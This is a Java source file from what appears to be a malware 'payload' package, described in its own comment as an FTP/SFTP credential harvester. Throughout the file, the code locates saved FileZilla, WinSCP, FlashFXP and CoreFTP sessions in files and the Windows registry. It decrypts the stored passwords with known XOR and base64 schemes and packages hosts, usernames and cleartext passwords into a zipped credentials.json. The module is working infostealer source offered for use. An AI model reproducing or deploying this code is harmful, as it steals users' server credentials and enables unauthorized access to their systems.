package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.WinReg;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/**
 * FTP / SFTP client credential harvest:
 * FileZilla (XML base64), WinSCP (registry/ini obfuscation), FlashFXP (Sites.dat XOR),
 * CoreFTP (registry). Output: {@code credentials.json} → {@code clients/FTP/}.
 */
final class FtpClientsExport {

    private static final String LOG = "ftp-steal";
    private static final int PW_MAGIC = 0xA3;
    private static final int PW_FLAG = 0xFF;

    /** FlashFXP classic XOR alphabet (public recoverers). */
    private static final String FLASH_KEY = "yA36zA48dEhfrvghGReidEnvahcsEcin";

    private static final Pattern SERVER_BLOCK = Pattern.compile(
            "<Server>(.*?)</Server>", Pattern.DOTALL | Pattern.CASE_INSENSITIVE);
    private static final Pattern TAG = Pattern.compile(
            "<(Host|Port|User|Pass|Protocol|Name|Account)>([^<]*)</\\1>",
            Pattern.CASE_INSENSITIVE);

    private FtpClientsExport() {}

    record Cred(
            String client,
            String name,
            String host,
            String port,
            String username,
            String password,
            String protocol,
            String source) {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static boolean exists() {
        String appData = System.getenv("APPDATA");
        if (appData != null && !appData.isBlank()) {
            if (Files.isRegularFile(Path.of(appData, "FileZilla", "sitemanager.xml"))
                    || Files.isRegularFile(Path.of(appData, "FileZilla", "recentservers.xml"))
                    || Files.isRegularFile(Path.of(appData, "WinSCP.ini"))) {
                return true;
            }
            Path flash = Path.of(appData, "FlashFXP");
            if (Files.isDirectory(flash)) {
                return true;
            }
        }
        try {
            if (Advapi32Util.registryKeyExists(
                    WinReg.HKEY_CURRENT_USER, "Software\\Martin Prikryl\\WinSCP 2\\Sessions")) {
                return true;
            }
            if (Advapi32Util.registryKeyExists(
                    WinReg.HKEY_CURRENT_USER, "Software\\FTPWare\\CoreFTP\\Sites")) {
                return true;
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return false;
    }

    static ZipResult collect(Path outZip) {
        List<Cred> all = new ArrayList<>();
        List<String> sources = new ArrayList<>();

        collectFileZilla(all, sources);
        collectWinScp(all, sources);
        collectFlashFxp(all, sources);
        collectCoreFtp(all, sources);

        List<Cred> unique = dedupe(all);
        if (unique.isEmpty()) {
            boolean found = !sources.isEmpty() || exists();
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "ftp",
                            "FTP",
                            found,
                            0,
                            0,
                            String.join("; ", sources),
                            found ? "no FTP credentials found" : "no FTP clients found"));
        }

        try {
            String json = buildJson(unique);
            byte[] bytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "credentials.json", bytes);
            }
            DevLog.info(LOG, "creds=" + unique.size() + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "ftp",
                            "FTP",
                            true,
                            unique.size(),
                            bytes.length,
                            String.join("; ", sources),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("ftp", "FTP", true, 0, 0, String.join("; ", sources), e.getMessage()));
        }
    }

    private static void collectFileZilla(List<Cred> out, List<String> sources) {
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return;
        }
        Path dir = Path.of(appData, "FileZilla");
        for (String name : List.of("sitemanager.xml", "recentservers.xml")) {
            Path file = dir.resolve(name);
            if (!Files.isRegularFile(file)) {
                continue;
            }
            sources.add("FileZilla/" + name);
            try {
                String xml = Files.readString(file, StandardCharsets.UTF_8);
                Matcher blocks = SERVER_BLOCK.matcher(xml);
                while (blocks.find()) {
                    String block = blocks.group(1);
                    String host = "", port = "21", user = "", pass = "", proto = "ftp", site = "";
                    Matcher tags = TAG.matcher(block);
                    while (tags.find()) {
                        String k = tags.group(1).toLowerCase(Locale.ROOT);
                        String v = unescapeXml(tags.group(2).trim());
                        switch (k) {
                            case "host" -> host = v;
                            case "port" -> port = v.isBlank() ? "21" : v;
                            case "user" -> user = v;
                            case "pass" -> pass = decodeFileZillaPass(v);
                            case "protocol" -> proto = mapFzProtocol(v);
                            case "name" -> site = v;
                            default -> {
                                /* Account unused */
                            }
                        }
                    }
                    if (!host.isBlank()) {
                        out.add(new Cred("FileZilla", site, host, port, user, pass, proto, file.toString()));
                    }
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "FileZilla " + name + ": " + e.getMessage());
            }
        }
    }

    private static String decodeFileZillaPass(String raw) {
        if (raw == null || raw.isBlank()) {
            return "";
        }
        // FileZilla: base64 (sometimes with encoding flag prefix "base64|...")
        String s = raw;
        int pipe = s.indexOf('|');
        if (pipe > 0 && pipe < 16) {
            s = s.substring(pipe + 1);
        }
        try {
            byte[] dec = Base64.getDecoder().decode(s);
            return new String(dec, StandardCharsets.UTF_8);
        } catch (Exception e) {
            try {
                byte[] dec = Base64.getMimeDecoder().decode(s);
                return new String(dec, StandardCharsets.UTF_8);
            } catch (Exception e2) {
                return raw; // already plain in very old versions
            }
        }
    }

    private static String mapFzProtocol(String code) {
        return switch (code.trim()) {
            case "0" -> "ftp";
            case "1" -> "sftp";
            case "3" -> "ftps";
            case "4" -> "ftpES";
            default -> code.isBlank() ? "ftp" : code;
        };
    }

    private static void collectWinScp(List<Cred> out, List<String> sources) {
        // Registry sessions
        String regRoot = "Software\\Martin Prikryl\\WinSCP 2\\Sessions";
        try {
            if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, regRoot)) {
                sources.add("WinSCP/registry");
                String[] sessions = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, regRoot);
                if (sessions != null) {
                    for (String session : sessions) {
                        if (session == null || session.isBlank()) {
                            continue;
                        }
                        String path = regRoot + "\\" + session;
                        try {
                            Map<String, Object> vals = Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, path);
                            Cred c = winscpFromMap("WinSCP", session.replace("%20", " "), vals, "HKCU\\" + path);
                            if (c != null) {
                                out.add(c);
                            }
                        } catch (Exception e) {
                            DevLog.warn(LOG, "WinSCP session " + session + ": " + e.getMessage());
                        }
                    }
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "WinSCP registry: " + e.getMessage());
        }

        // INI (portable / AppData)
        List<Path> inis = new ArrayList<>();
        String appData = System.getenv("APPDATA");
        if (appData != null) {
            inis.add(Path.of(appData, "WinSCP.ini"));
        }
        String local = System.getenv("LOCALAPPDATA");
        if (local != null) {
            inis.add(Path.of(local, "Programs", "WinSCP", "WinSCP.ini"));
        }
        for (Path ini : inis) {
            if (!Files.isRegularFile(ini)) {
                continue;
            }
            sources.add("WinSCP/" + ini.getFileName());
            try {
                parseWinScpIni(Files.readString(ini, StandardCharsets.UTF_8), out, ini.toString());
            } catch (Exception e) {
                DevLog.warn(LOG, "WinSCP ini: " + e.getMessage());
            }
        }
    }

    private static void parseWinScpIni(String text, List<Cred> out, String source) {
        String[] lines = text.split("\\R");
        String section = "";
        String host = "", user = "", pass = "", port = "22", proto = "sftp", name = "";
        for (String line : lines) {
            String t = line.trim();
            if (t.startsWith("[") && t.endsWith("]")) {
                if (section.toLowerCase(Locale.ROOT).startsWith("sessions\\") && !host.isBlank()) {
                    out.add(new Cred(
                            "WinSCP",
                            name.isBlank() ? section.substring(section.indexOf('\\') + 1) : name,
                            host,
                            port,
                            user,
                            decryptWinScp(user, host, pass),
                            proto,
                            source));
                }
                section = t.substring(1, t.length() - 1);
                host = user = pass = "";
                port = "22";
                proto = "sftp";
                name = "";
                continue;
            }
            if (!section.toLowerCase(Locale.ROOT).startsWith("sessions\\")) {
                continue;
            }
            int eq = t.indexOf('=');
            if (eq <= 0) {
                continue;
            }
            String k = t.substring(0, eq).trim();
            String v = t.substring(eq + 1).trim();
            switch (k) {
                case "HostName" -> host = v;
                case "UserName" -> user = v;
                case "Password" -> pass = v;
                case "PortNumber" -> port = v.isBlank() ? port : v;
                case "FSProtocol" -> proto = mapWinScpProto(v);
                default -> {
                    /* ignore */
                }
            }
            name = section.contains("\\") ? section.substring(section.indexOf('\\') + 1).replace("%20", " ") : section;
        }
        if (section.toLowerCase(Locale.ROOT).startsWith("sessions\\") && !host.isBlank()) {
            out.add(new Cred(
                    "WinSCP",
                    name,
                    host,
                    port,
                    user,
                    decryptWinScp(user, host, pass),
                    proto,
                    source));
        }
    }

    private static Cred winscpFromMap(String client, String name, Map<String, Object> vals, String source) {
        if (vals == null) {
            return null;
        }
        String host = str(vals, "HostName");
        if (host.isBlank()) {
            return null;
        }
        String user = str(vals, "UserName");
        String passEnc = str(vals, "Password");
        String port = str(vals, "PortNumber");
        if (port.isBlank()) {
            port = "22";
        }
        String proto = mapWinScpProto(str(vals, "FSProtocol"));
        return new Cred(client, name, host, port, user, decryptWinScp(user, host, passEnc), proto, source);
    }

    private static String mapWinScpProto(String code) {
        return switch (code.trim()) {
            case "0", "5" -> "sftp";
            case "1" -> "scp";
            case "2" -> "ftp";
            case "3" -> "http";
            case "4" -> "s3";
            default -> code.isBlank() ? "sftp" : code;
        };
    }

    /** WinSCP custom obfuscation (LaZagne / Metasploit compatible). */
    static String decryptWinScp(String username, String hostname, String encoded) {
        if (encoded == null || encoded.isBlank() || encoded.length() < 4) {
            return "";
        }
        try {
            String key = (username == null ? "" : username) + (hostname == null ? "" : hostname);
            if (key.isEmpty()) {
                key = "\0";
            }
            List<Integer> bytes = new ArrayList<>();
            String hex = encoded.trim();
            for (int i = 0; i + 1 < hex.length(); i += 2) {
                bytes.add(Integer.parseInt(hex.substring(i, i + 2), 16));
            }
            if (bytes.isEmpty()) {
                return "";
            }
            int flag = bytes.remove(0);
            int length;
            if (flag == PW_FLAG) {
                if (bytes.isEmpty()) {
                    return "";
                }
                length = bytes.remove(0);
            } else {
                length = flag;
            }
            if (bytes.size() < 2) {
                return "";
            }
            bytes.remove(0);
            bytes.remove(0);
            if (bytes.size() < length) {
                length = bytes.size();
            }
            StringBuilder clear = new StringBuilder(length);
            for (int i = 0; i < length; i++) {
                int ch = bytes.get(i) ^ PW_MAGIC ^ (key.charAt(i % key.length()) & 0xff);
                clear.append((char) (ch & 0xff));
            }
            return clear.toString();
        } catch (Exception e) {
            return "";
        }
    }

    private static void collectFlashFxp(List<Cred> out, List<String> sources) {
        String appData = System.getenv("APPDATA");
        if (appData == null) {
            return;
        }
        Path root = Path.of(appData, "FlashFXP");
        if (!Files.isDirectory(root)) {
            return;
        }
        try (DirectoryStream<Path> vers = Files.newDirectoryStream(root)) {
            for (Path ver : vers) {
                Path sites = ver.resolve("Sites.dat");
                if (!Files.isRegularFile(sites)) {
                    sites = ver.resolve("sites.dat");
                }
                if (!Files.isRegularFile(sites)) {
                    continue;
                }
                sources.add("FlashFXP/" + ver.getFileName());
                parseFlashSites(Files.readString(sites, StandardCharsets.ISO_8859_1), out, sites.toString());
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "FlashFXP: " + e.getMessage());
        }
        // also direct Sites.dat under FlashFXP
        Path direct = root.resolve("Sites.dat");
        if (Files.isRegularFile(direct)) {
            sources.add("FlashFXP/Sites.dat");
            try {
                parseFlashSites(Files.readString(direct, StandardCharsets.ISO_8859_1), out, direct.toString());
            } catch (Exception e) {
                DevLog.warn(LOG, "FlashFXP direct: " + e.getMessage());
            }
        }
    }

    private static void parseFlashSites(String text, List<Cred> out, String source) {
        String[] lines = text.split("\\R");
        String section = "";
        String ip = "", user = "", pass = "", port = "21", name = "";
        for (String line : lines) {
            String t = line.trim();
            if (t.startsWith("[") && t.endsWith("]")) {
                flushFlash(out, section, name, ip, port, user, pass, source);
                section = t.substring(1, t.length() - 1);
                ip = user = pass = name = "";
                port = "21";
                continue;
            }
            int eq = t.indexOf('=');
            if (eq <= 0 || section.isBlank()) {
                continue;
            }
            String k = t.substring(0, eq).trim();
            String v = t.substring(eq + 1).trim();
            switch (k.toLowerCase(Locale.ROOT)) {
                case "ip" -> ip = v;
                case "user" -> user = v;
                case "pass" -> pass = decodeFlashPass(v);
                case "port" -> port = v.isBlank() ? "21" : v;
                case "name", "createdfor" -> {
                    if (name.isBlank()) name = v;
                }
                default -> {
                    /* ignore */
                }
            }
        }
        flushFlash(out, section, name, ip, port, user, pass, source);
    }

    private static void flushFlash(
            List<Cred> out,
            String section,
            String name,
            String ip,
            String port,
            String user,
            String pass,
            String source) {
        if (ip == null || ip.isBlank()) {
            return;
        }
        out.add(new Cred(
                "FlashFXP",
                name.isBlank() ? section : name,
                ip,
                port,
                user,
                pass,
                "ftp",
                source));
    }

    static String decodeFlashPass(String enc) {
        if (enc == null || enc.isBlank()) {
            return "";
        }
        try {
            // Often hex-encoded XOR
            String hex = enc.trim();
            if (hex.matches("(?i)^[0-9a-f]+$") && hex.length() % 2 == 0) {
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < hex.length(); i += 2) {
                    int b = Integer.parseInt(hex.substring(i, i + 2), 16);
                    char k = FLASH_KEY.charAt((i / 2) % FLASH_KEY.length());
                    sb.append((char) (b ^ k));
                }
                return sb.toString();
            }
            // Plain XOR of characters
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < enc.length(); i++) {
                sb.append((char) (enc.charAt(i) ^ FLASH_KEY.charAt(i % FLASH_KEY.length())));
            }
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }

    private static void collectCoreFtp(List<Cred> out, List<String> sources) {
        String root = "Software\\FTPWare\\CoreFTP\\Sites";
        try {
            if (!Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, root)) {
                return;
            }
            sources.add("CoreFTP/registry");
            String[] sites = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, root);
            if (sites == null) {
                return;
            }
            for (String site : sites) {
                String path = root + "\\" + site;
                try {
                    Map<String, Object> vals = Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, path);
                    String host = str(vals, "Host", "host");
                    if (host.isBlank()) {
                        continue;
                    }
                    String user = str(vals, "User", "user");
                    String port = str(vals, "Port", "port");
                    if (port.isBlank()) {
                        port = "21";
                    }
                    String pass = str(vals, "PW", "pw", "Password");
                    // CoreFTP often stores PW hex-encoded with custom cipher — keep raw if undecodable
                    if (pass.matches("(?i)^[0-9a-f]+$") && pass.length() >= 4) {
                        String decoded = tryCoreFtpPw(pass);
                        if (!decoded.isBlank()) {
                            pass = decoded;
                        }
                    }
                    out.add(new Cred("CoreFTP", site, host, port, user, pass, "ftp", "HKCU\\" + path));
                } catch (Exception e) {
                    DevLog.warn(LOG, "CoreFTP " + site + ": " + e.getMessage());
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "CoreFTP: " + e.getMessage());
        }
    }

    /** Best-effort CoreFTP PW (common XOR 0x45 style used by recoverers). */
    private static String tryCoreFtpPw(String hex) {
        try {
            byte[] raw = new byte[hex.length() / 2];
            for (int i = 0; i < raw.length; i++) {
                raw[i] = (byte) Integer.parseInt(hex.substring(i * 2, i * 2 + 2), 16);
            }
            StringBuilder sb = new StringBuilder();
            for (byte b : raw) {
                char c = (char) ((b & 0xff) ^ 0x45);
                if (c < 32 || c > 126) {
                    return "";
                }
                sb.append(c);
            }
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }

    private static List<Cred> dedupe(List<Cred> all) {
        Set<String> seen = new LinkedHashSet<>();
        List<Cred> out = new ArrayList<>();
        for (Cred c : all) {
            String key = (c.client() + "|" + c.host() + "|" + c.port() + "|" + c.username() + "|" + c.password())
                    .toLowerCase(Locale.ROOT);
            if (seen.add(key)) {
                out.add(c);
            }
        }
        return out;
    }

    private static String str(Map<String, Object> vals, String... keys) {
        if (vals == null) {
            return "";
        }
        for (String key : keys) {
            for (Map.Entry<String, Object> e : vals.entrySet()) {
                if (e.getKey() != null && e.getKey().equalsIgnoreCase(key) && e.getValue() != null) {
                    Object v = e.getValue();
                    if (v instanceof String s) {
                        return s.trim();
                    }
                    if (v instanceof Integer i) {
                        return String.valueOf(i);
                    }
                    if (v instanceof byte[] b && b.length > 0) {
                        String u16 = new String(b, StandardCharsets.UTF_16LE).replace("\0", "").trim();
                        if (!u16.isBlank()) {
                            return u16;
                        }
                        return new String(b, StandardCharsets.UTF_8).replace("\0", "").trim();
                    }
                }
            }
        }
        return "";
    }

    private static String unescapeXml(String s) {
        return s.replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&amp;", "&")
                .replace("&quot;", "\"")
                .replace("&apos;", "'");
    }

    private static String buildJson(List<Cred> creds) {
        StringBuilder sb = new StringBuilder(512);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("count", creds.size())).append(',');
        sb.append("\"credentials\":[");
        for (int i = 0; i < creds.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Cred c = creds.get(i);
            sb.append('{');
            sb.append(Json.stringField("client", c.client())).append(',');
            sb.append(Json.stringField("name", nullToEmpty(c.name()))).append(',');
            sb.append(Json.stringField("host", nullToEmpty(c.host()))).append(',');
            sb.append(Json.stringField("port", nullToEmpty(c.port()))).append(',');
            sb.append(Json.stringField("username", nullToEmpty(c.username()))).append(',');
            sb.append(Json.stringField("password", nullToEmpty(c.password()))).append(',');
            sb.append(Json.stringField("protocol", nullToEmpty(c.protocol()))).append(',');
            sb.append(Json.stringField("source", nullToEmpty(c.source())));
            sb.append('}');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static String nullToEmpty(String s) {
        return s == null ? "" : s;
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
